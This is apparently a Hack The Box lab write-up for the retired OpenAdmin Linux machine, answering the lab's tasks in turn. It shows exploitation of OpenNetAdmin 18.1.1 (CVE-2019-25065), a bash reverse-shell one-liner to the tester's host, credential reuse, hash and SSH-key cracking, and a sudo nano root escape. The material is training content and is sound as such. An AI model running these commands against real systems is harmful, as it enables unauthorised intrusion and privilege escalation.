# OpenAdmin

[Machine link](https://app.hackthebox.com/machines/OpenAdmin)

![Machine Badge](https://img.shields.io/badge/Machine-OpenAdmin-blue)
![OS](https://img.shields.io/badge/OS-Linux-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)

| Property         | Value         |
| ---------------- | ------------- |
| **OS**           | Linux         |
| **Difficulty**   | Easy          |
| **Release Date** | 2020-01-04    |
| **Retire Date**  | 2020-05-02    |
| **IP**           | `10.129.2.37` |
| **Techniques**   | Directory fuzzing (`ffuf`), OpenNetAdmin 18.1.1 RCE (`CVE-2019-25065`), Credential reuse, SSH local port forwarding, SSH key cracking (`ssh2john` / `john`), Sudo `nano` privesc |
| **Tags**         | `#web` `#privesc` `#linux` |

---

## Summary

**OpenAdmin** is an easy Linux machine featuring an Apache web server hosting OpenNetAdmin `18.1.1` at `/ona/`. Exploiting unauthenticated command injection (`CVE-2019-25065`) yields a shell as `www-data`, where `database_settings.inc.php` leaks a password reused by `jimmy` over SSH. On the host, an internal Apache virtual host (`internal.openadmin.htb` on `127.0.0.1:52846`) runs as `joanna`; cracking `jimmy`'s SHA-512 hash and forwarding the port exposes `joanna`'s encrypted SSH key. Cracking its passphrase (`bloodninjas`) grants user access, and `sudo /bin/nano /opt/priv` escalates to root via nano's execute shortcut (`^R` → `^X`).

---

## Enumeration

### Nmap Scan

```console
nmap -sC -A 10.129.2.37
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-14 10:51 +0100
Nmap scan report for 10.129.2.37
Host is up (0.16s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 4b:98:df:85:d1:7e:f0:3d:da:48:cd:bc:92:00:b7:54 (RSA)
|   256 dc:eb:3d:c9:44:d1:18:b1:22:b4:cf:de:bd:6c:7a:54 (ECDSA)
|_  256 dc:ad:ca:3c:11:31:5b:6f:e6:a4:89:34:7c:9b:e5:50 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/14%OT=22%CT=1%CU=43888%PV=Y%DS=2%DC=T%G=Y%TM=6B1FB
OS:C32%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=10A%TI=Z%CI=Z%II=I%TS=A)S
OS:EQ(SP=104%GCD=1%ISR=10D%TI=Z%CI=Z%TS=A)SEQ(SP=104%GCD=1%ISR=10E%TI=Z%CI=
OS:Z%TS=A)SEQ(SP=105%GCD=1%ISR=10A%TI=Z%CI=Z%TS=A)SEQ(SP=FF%GCD=1%ISR=10B%T
OS:I=Z%CI=Z%TS=A)OPS(O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552S
OS:T11NW7%O5=M552ST11NW7%O6=M552ST11)WIN(W1=7120%W2=7120%W3=7120%W4=7120%W5
OS:=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%
OS:T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=
OS:R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T
OS:=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL
OS:=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)
```

On inputting the IP address into my browser I get the Apache2 default page, then I fuzz with `ffuf` to enumerate directories and found three: `artwork`, `sierra` and `music`.

I proceeded to visit each of the three directories.

### Task 1

**There are three directories on the webserver. /artwork, sierra, and what else?**

```console
ffuf -u http://10.129.2.37/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.2.37/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500

________________________________________________

music                   [Status: 301, Size: 310, Words: 20, Lines: 10, Duration: 182ms]
artwork                 [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 169ms]
                        [Status: 200, Size: 10918, Words: 3499, Lines: 376, Duration: 162ms]
sierra                  [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 149ms]
```

**ans:** `/music`

### Task 2

**On the page at /music, there is a link that doesn't point to another link on /music, but rather an administration tool. What is the relative path?**

The login link directs to `http://10.129.2.37/ona/`

**ans:** `/ona`

Examining the page, under record counts; `DNS Domains` provides the domain name for the IP address `openadmin.htb`. I proceeded to add it to my `/etc/hosts` file.

```console
echo "10.129.2.37 openadmin.htb" | sudo tee -a /etc/hosts
10.129.2.37 openadmin.htb
```

### Task 3

**What is the version number of OpenNetAdmin that runs on the remote machine?**

**ans:** `18.1.1`

### Task 4

**If you exploit this instance to get code execution on the machine, in the context of what user is the execution happening?**

I then looked up `opennetadmin 18.1.1 cve` to get the CVE, then the POC `https://github.com/tr3m0x/CVE-2019-25065-poc/tree/main`

```console
❯ python3 exploit.py
usage: exploit.py [-h] {exploit,version} ...

OpenNetAdmin RCE Exploit (CVE-2019-25065)

positional arguments:
  {exploit,version}  Available modules
    exploit          Execute a command on the target
    version          Attempt to fetch the ONA version

options:
  -h, --help         show this help message and exit

❯ python3 exploit.py exploit http://10.129.2.37/ona/ id
[*] Target URL: http://10.129.2.37/ona/
[*] Executing payload: id

[+] Output:
----------------------------------------
uid=33(www-data) gid=33(www-data) groups=33(www-data)
----------------------------------------
❯ python3 exploit.py exploit http://10.129.2.37/ona/ whoami
[*] Target URL: http://10.129.2.37/ona/
[*] Executing payload: whoami

[+] Output:
----------------------------------------
www-data
----------------------------------------
```

Knowing the poc works, I set up a listener

```bash
nc -lvnp 4444
listening on [any] 4444 ...
```

Then ran

```console
python3 exploit.py exploit http://10.129.2.37/ona/ "bash -c 'bash -i >& /dev/tcp/10.10.14.177/4444 0>&1'"
[*] Target URL: http://10.129.2.37/ona/
[*] Executing payload: bash -c 'bash -i >& /dev/tcp/10.10.14.177/4444 0>&1'
```

With that I received connection on my listener

```console
connect to [10.10.14.177] from (UNKNOWN) [10.129.2.37] 37942
bash: cannot set terminal process group (1414): Inappropriate ioctl for device
bash: no job control in this shell
www-data@openadmin:/opt/ona/www$

www-data@openadmin:/opt/ona/www$ whoami
whoami
www-data
www-data@openadmin:/opt/ona/www$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

For a fully interactive TTY shell:

```console
www-data@openadmin:/opt/ona/www$ script /dev/null -c bash
script /dev/null -c bash
Script started, file is /dev/null
www-data@openadmin:/opt/ona/www$ ^Z
[1]  + 3739841 suspended  nc -lvnp 4444
❯ fg
[1]  + 3739841 continued  nc -lvnp 4444
<ENTER>
<ENTER>
www-data@openadmin:/opt/ona/www$

www-data@openadmin:/opt/ona/www$ cd local/config
www-data@openadmin:/opt/ona/www/local/config$ ls -l
ls -l
total 8
-rw-r--r-- 1 www-data www-data  426 Nov 21  2019 database_settings.inc.php
-rw-rw-r-- 1 www-data www-data 1201 Jan  3  2018 motd.txt.example
-rw-r--r-- 1 www-data www-data    0 Nov 21  2019 run_installer
www-data@openadmin:/opt/ona/www/local/config$ cat database_settings.inc.php
cat database_settings.inc.php
<?php

$ona_contexts=array (
  'DEFAULT' =>
  array (
    'databases' =>
    array (
      0 =>
      array (
        'db_type' => 'mysqli',
        'db_host' => 'localhost',
        'db_login' => 'ona_sys',
        'db_passwd' => 'n1nj4W4rri0R!',
        'db_database' => 'ona_default',
        'db_debug' => false,
      ),
    ),
    'description' => 'Default data context',
    'context_color' => '#D3DBFF',
  ),
);
```

### Task 5

We found the password for `jimmy` (`n1nj4W4rri0R!`).

**ans:** `n1nj4W4rri0R!`

### Task 6

**What's the name of the virtual host running under user "joanna"?**

With this newly found password, I'd SSH into the server as `jimmy`:

```bash
ssh jimmy@10.129.2.37
The authenticity of host '10.129.2.37 (10.129.2.37)' can't be established.
ED25519 key fingerprint is: SHA256:wrS/uECrHJqacx68XwnuvI9W+bbKl+rKdSh799gacqo
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.2.37' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
jimmy@10.129.2.37's password:
```

**Password:** `n1nj4W4rri0R!`

```console
jimmy@openadmin:~$ whoami
jimmy
jimmy@openadmin:~$ id
uid=1000(jimmy) gid=1000(jimmy) groups=1000(jimmy),1002(internal)
jimmy@openadmin:~$ ls

jimmy@openadmin:~$ cd /etc/apache2/
jimmy@openadmin:/etc/apache2$ ls -l
total 80
-rw-r--r-- 1 root root  7224 Sep 16  2019 apache2.conf
drwxr-xr-x 2 root root  4096 Nov 21  2019 conf-available
drwxr-xr-x 2 root root  4096 Nov 21  2019 conf-enabled
-rw-r--r-- 1 root root  1782 Jul 16  2019 envvars
-rw-r--r-- 1 root root 31063 Jul 16  2019 magic
drwxr-xr-x 2 root root 12288 Nov 22  2019 mods-available
drwxr-xr-x 2 root root  4096 Nov 22  2019 mods-enabled
-rw-r--r-- 1 root root   320 Jul 16  2019 ports.conf
drwxr-xr-x 2 root root  4096 Nov 23  2019 sites-available
drwxr-xr-x 2 root root  4096 Nov 22  2019 sites-enabled
jimmy@openadmin:/etc/apache2$ cd sites-enabled/
jimmy@openadmin:/etc/apache2/sites-enabled$ ls
internal.conf  openadmin.conf
jimmy@openadmin:/etc/apache2/sites-enabled$ cat internal.conf
Listen 127.0.0.1:52846

<VirtualHost 127.0.0.1:52846>
    ServerName internal.openadmin.htb
    DocumentRoot /var/www/internal

<IfModule mpm_itk_module>
AssignUserID joanna joanna
</IfModule>

    ErrorLog ${APACHE_LOG_DIR}/error.log
    CustomLog ${APACHE_LOG_DIR}/access.log combined

</VirtualHost>
```

**ans:** `internal.openadmin.htb`

### Task 7

**What's the password for jimmy on the internal vhost?**

We have the document root for the internal vhost `/var/www/internal`

```console
jimmy@openadmin:/var/www/internal$ cd /etc/apache2/sites-enabled/
jimmy@openadmin:/etc/apache2/sites-enabled$ cd /var/www/internal/
jimmy@openadmin:/var/www/internal$ ls -l
total 12
-rwxrwxr-x 1 jimmy internal 3229 Nov 22  2019 index.php
-rwxrwxr-x 1 jimmy internal  185 Nov 23  2019 logout.php
-rwxrwxr-x 1 jimmy internal  339 Nov 23  2019 main.php

              if ($_POST['username'] == 'jimmy' && hash('sha512',$_POST['password']) == '00e302ccdcf1c60b8ad50ea50cf72b939705f49f40f0dc658801b4680b7d758eebdc2e9f9ba8ba3ef8a8bb9a796d34ba2e856838ee9bdde852b8ec3b3a0523b1') {
```

We find the password hash `00e302ccdcf1c60b8ad50ea50cf72b939705f49f40f0dc658801b4680b7d758eebdc2e9f9ba8ba3ef8a8bb9a796d34ba2e856838ee9bdde852b8ec3b3a0523b1` and crack it. I inputted the hash on `crackstation.net` to crack hashes and it returned a successful result:

**ans:** `Revealed`

### Task 8

**What's the password for Joanna's private key?**

To access the internal site, I would add the localhost to my `/etc/hosts` file then create an ssh port local forward to be able to visit the site on my browser

```console
❯ echo "127.0.0.1 internal.openadmin.htb" | sudo tee -a /etc/hosts
127.0.0.1 internal.openadmin.htb
❯ ssh -L 52846:127.0.0.1:52846 jimmy@10.129.2.37
```

**Password:** `n1nj4W4rri0R!`

Visiting `http://internal.openadmin.htb:52846/` I login with `jimmy` and `Revealed`

It returned:

```text
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,2AF25344B8391A25A9B318F3FD767D6D

[encrypted private key body]
-----END RSA PRIVATE KEY-----
```
*(Page note: `Don't forget your "ninja" password`)*

I saved the private key to a file, converted the key with ssh2john and cracked the passphrase with john

```console
❯ cd /tmp
❯ nvim id_rsa
❯ chmod 600 id_rsa
❯ ssh2john id_rsa > id_rsa.hash
❯ cat id_rsa.hash
id_rsa:$sshng$1$16$2AF25344B8391A25A9B318F3FD767D6D$1200$906d1460...[truncated]
❯ john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
Cost 1 (KDF/cipher [0:MD5/AES 1:MD5/[3]DES 2:bcrypt-pbkdf/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 16 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
bloodninjas      (id_rsa)
1g 0:00:00:01 DONE (2026-12-14 14:06) 0.7812g/s 7481Kp/s 7481Kc/s 7481KC/s bloodofmyblood..bloodletting1
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**ans:** `bloodninjas`

### Task 9: User Flag

Now that we have the passphrase to joanna's key, we ssh into the server with her name

```bash
❯ ssh joanna@10.129.2.37 -i id_rsa
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'id_rsa':
```

**Passphrase:** `bloodninjas`

```console
joanna@openadmin:~$ ls
user.txt
joanna@openadmin:~$ cat user.txt
44a6…ab0a
```

### Task 10

**What is the name of the binary (without path) that Joanna can run as root?**

```console
joanna@openadmin:~$ sudo -l
Matching Defaults entries for joanna on openadmin:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET", env_keep+="XAPPLRESDIR XFILESEARCHPATH
    XUSERFILESEARCHPATH",
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, mail_badpass

User joanna may run the following commands on openadmin:
    (ALL) NOPASSWD: /bin/nano /opt/priv
```

**ans:** `nano`

### Task 11: Root Flag

With nano having root privileges, I'd use it for privilege escalation, by launching nano with sudo, then pressing `CTRL + R` to read file, then `CTRL + X` to execute command and enter the payload `reset; sh 1>&0 2>&0`

```console
sudo /bin/nano /opt/priv
Command to execute: reset; sh 1>&0 2>&0
# whoami
root
root@openadmin:/home/joanna# cd /root
root@openadmin:~# ls
root.txt
root@openadmin:~# cat root.txt
250c…b214
```
